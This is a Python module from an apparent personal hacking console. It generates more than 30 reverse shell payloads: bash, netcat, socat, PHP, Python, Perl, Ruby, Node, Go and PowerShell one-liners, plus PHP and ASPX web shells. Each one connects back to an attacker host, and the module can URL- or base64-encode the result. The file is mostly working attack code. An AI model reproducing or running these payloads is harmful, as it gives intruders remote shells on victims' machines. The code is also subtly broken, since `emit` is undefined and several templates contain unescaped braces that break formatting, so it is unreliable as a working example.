# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/util_shell_gen_expanded.py — NEW FILE. More reverse shell payloads.
import urllib.parse
import base64
from core.colors import C, module, info, found, warn, err, success, divider

MODULE_INFO = {
    "name": "util_shell_gen_expanded",
    "category": "payload",
    "description": "Expanded reverse shell payloads — 30+ types, encodings",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "LHOST": "127.0.0.1",
    "LPORT": "4444",
    "TYPE": "",
    "ENCODE": "no",      # yes = URL encode
    "B64": "no",         # yes = base64 encode
    "LIST_ONLY": "no",
}
REQUIRED = ["LHOST", "LPORT"]

# 30+ reverse shell payloads
PAYLOADS = {
    # bash
    "bash_tcp": "bash -i >& /dev/tcp/{LHOST}/{LPORT} 0>&1",
    "bash_udp": "bash -i >& /dev/udp/{LHOST}/{LPORT} 0>&1",
    "bash_alt": "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc {LHOST} {LPORT} >/tmp/f",
    "bash_196": "0<&196;exec 196<>/dev/tcp/{LHOST}/{LPORT}; sh <&196 >&196 2>&196",
    "bash_fifo": "rm -f /tmp/p; mknod /tmp/p p && nc {LHOST} {LPORT} 0</tmp/p | /bin/bash 1>/tmp/p",
    # sh / dash
    "sh_tcp": "sh -i >& /dev/tcp/{LHOST}/{LPORT} 0>&1",
    "sh_196": "0<&196;exec 196<>/dev/tcp/{LHOST}/{LPORT}; sh <&196 >&196 2>&196",
    # nc
    "nc_e": "nc -e /bin/sh {LHOST} {LPORT}",
    "nc_e_alt": "nc -e /bin/bash {LHOST} {LPORT}",
    "nc_mkfifo": "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {LHOST} {LPORT} >/tmp/f",
    "nc_c": "nc -c /bin/sh {LHOST} {LPORT}",
    "ncat": "ncat {LHOST} {LPORT} -e /bin/bash",
    "ncat_ssl": "ncat --ssl {LHOST} {LPORT} -e /bin/bash",
    # socat
    "socat_bash": "socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:{LHOST}:{LPORT}",
    "socat_sh": "socat TCP:{LHOST}:{LPORT} EXEC:/bin/sh",
    # php
    "php_system": "php -r '$sock=fsockopen(\"{LHOST}\",{LPORT});exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
    "php_shell_exec": "php -r '$sock=fsockopen(\"{LHOST}\",{LPORT});shell_exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
    "php_passthru": "php -r '$sock=fsockopen(\"{LHOST}\",{LPORT});passthru(\"/bin/sh -i <&3 >&3 2>&3\");'",
    "php_proc": "php -r '$s=fsockopen(\"{LHOST}\",{LPORT});$p=proc_open(\"/bin/sh -i\",array(0=>$s,1=>$s,2=>$s),$x);'",
    # python
    "python3": "python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{LHOST}\",{LPORT}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'",
    "python3_pty": "python3 -c 'import pty,socket,os;s=socket.socket();s.connect((\"{LHOST}\",{LPORT}));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn(\"/bin/sh\")'",
    "python2": "python -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{LHOST}\",{LPORT}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);p=subprocess.call([\"/bin/sh\",\"-i\"]);'",
    # perl
    "perl": "perl -e 'use Socket;$i=\"{LHOST}\";$p={LPORT};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");};'",
    "perl_alt": "perl -MIO -e '$p=fork;exit,if($p);$c=new IO::Socket::INET(PeerAddr,\"{LHOST}:{LPORT}\");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;'",
    # ruby
    "ruby": "ruby -rsocket -e'f=TCPSocket.open(\"{LHOST}\",{LPORT}).to_i;exec sprintf(\"/bin/sh -i <&%d >&%d 2>&%d\",f,f,f)'",
    "ruby_no_shell": "ruby -rsocket -e 'exit if fork;c=TCPSocket.new(\"{LHOST}\",\"{LPORT}\");while(cmd=c.gets);IO.popen(cmd,\"r\"){|io|c.print io.read}end'",
    # lua
    "lua": "lua -e \"require('socket');require('os');t=socket.tcp();t:connect('{LHOST}','{LPORT}');os.execute('/bin/sh -i <&3 >&3 2>&3');\"",
    # node
    "node": "node -e 'require(\"child_process\").exec(\"bash -i >& /dev/tcp/{LHOST}/{LPORT} 0>&1\")'",
    "node_alt": "(function(){var net=require('net'),cp=require('child_process'),sh=cp.spawn('/bin/sh',[]);var client=new net.Socket();client.connect({LPORT},'{LHOST}',function(){client.pipe(sh.stdin);sh.stdout.pipe(client);sh.stderr.pipe(client);});return /a/;})()",
    # java
    "java": "Runtime.getRuntime().exec(new String[]{\"/bin/bash\",\"-c\",\"bash -i >& /dev/tcp/{LHOST}/{LPORT} 0>&1\"})",
    # awk
    "awk": "awk 'BEGIN {{s=\"/inet/tcp/0/{LHOST}/{LPORT}\";while(42){{do{{printf \"shell> \" |& s;if((s |& getline c)<=0)break;if(c){{while((c |& getline)>0)print $0 |& s;close(c)}}}}while(c!=\"exit\")}}}}' /bin/sh -i",
    # golang
    "golang": "echo 'package main;import\"os/exec\";import\"net\";func main(){c,_:=net.Dial(\"tcp\",\"{LHOST}:{LPORT}\");f:=exec.Command(\"/bin/sh\");f.Stdin=c;f.Stdout=c;f.Stderr=c;f.Run()}' > /tmp/t.go && go run /tmp/t.go && rm /tmp/t.go",
    # powershell
    "powershell_tcp": "powershell -NoP -NonI -W Hidden -Exec Bypass -Command \"$c=New-Object System.Net.Sockets.TCPClient('{LHOST}',{LPORT});$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1 | Out-String );$sb2=$sb+'PS '+ (pwd).Path + '> ';$sbt=([text.encoding]::ASCII).GetBytes($sb2);$s.Write($sbt,0,$sbt.Length);$s.Flush()};$c.Close()\"",
    "powershell_base64": "powershell -e <base64 of the above>",
    # php - cmd.php style
    "php_cmd": "<?php exec(\"/bin/bash -c 'bash -i >& /dev/tcp/{LHOST}/{LPORT} 0>&1'\"); ?>",
    # aspx
    "aspx": "<% System.Diagnostics.Process.Start(\"cmd.exe\",\"/c powershell -NoP -NonI -W Hidden -Exec Bypass -Command `$c=New-Object System.Net.Sockets.TCPClient('{LHOST}',{LPORT});`$s=`$c.GetStream();[byte[]]`$b=0..65535|%{0};while((`$i=`$s.Read(`$b,0,`$b.Length)) -ne 0){`$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString(`$b,0,`$i);`$sb=(iex `$d 2>&1 | Out-String );`$sb2=`$sb+'PS '+ (pwd).Path + '> ';`$sbt=([text.encoding]::ASCII).GetBytes(`$sb2);`$s.Write(`$sbt,0,`$sbt.Length);`$s.Flush()};`$c.Close()\"); %>",
}

# separate — encodings
def _encode(s, url=False, b64=False):
    if url:
        s = urllib.parse.quote(s, safe="")
    if b64:
        s = base64.b64encode(s.encode()).decode()
    return s


def run(options, findings=None):
    lhost = options["LHOST"].strip()
    lport = str(options["LPORT"]).strip()
    ptype = options.get("TYPE", "").strip().lower()
    encode_url = options.get("ENCODE", "no").lower() == "yes"
    encode_b64 = options.get("B64", "no").lower() == "yes"
    list_only = options.get("LIST_ONLY", "no").lower() == "yes"

    module("SHELL GENERATOR (EXPANDED)")
    info(f"LHOST: {lhost}  LPORT: {lport}")

    if list_only:
        info(f"available payload types ({len(PAYLOADS)}):")
        for name in sorted(PAYLOADS.keys()):
            info(f"  - {name}")
        return

    if not ptype:
        warn("no TYPE given — showing list only")
        info("example: quick util_shell_gen_expanded '' TYPE=bash_tcp LHOST=10.0.0.5 LPORT=4444")
        info(f"available ({len(PAYLOADS)}): {', '.join(sorted(PAYLOADS.keys())[:15])}...")
        return

    if ptype not in PAYLOADS:
        err(f"unknown type: {ptype}")
        info(f"available: {', '.join(sorted(PAYLOADS.keys()))}")
        return

    payload = PAYLOADS[ptype].format(LHOST=lhost, LPORT=lport)
    divider()
    emit(payload)
    divider()

    if encode_url:
        info("URL-encoded:")
        emit(_encode(payload, url=True))
        divider()

    if encode_b64:
        info("base64-encoded:")
        emit(_encode(payload, b64=True))
        divider()

    info("next: start listener_tcp on the same LHOST:LPORT")
    info(f"  quick listener_tcp 0.0.0.0 LPORT={lport}")
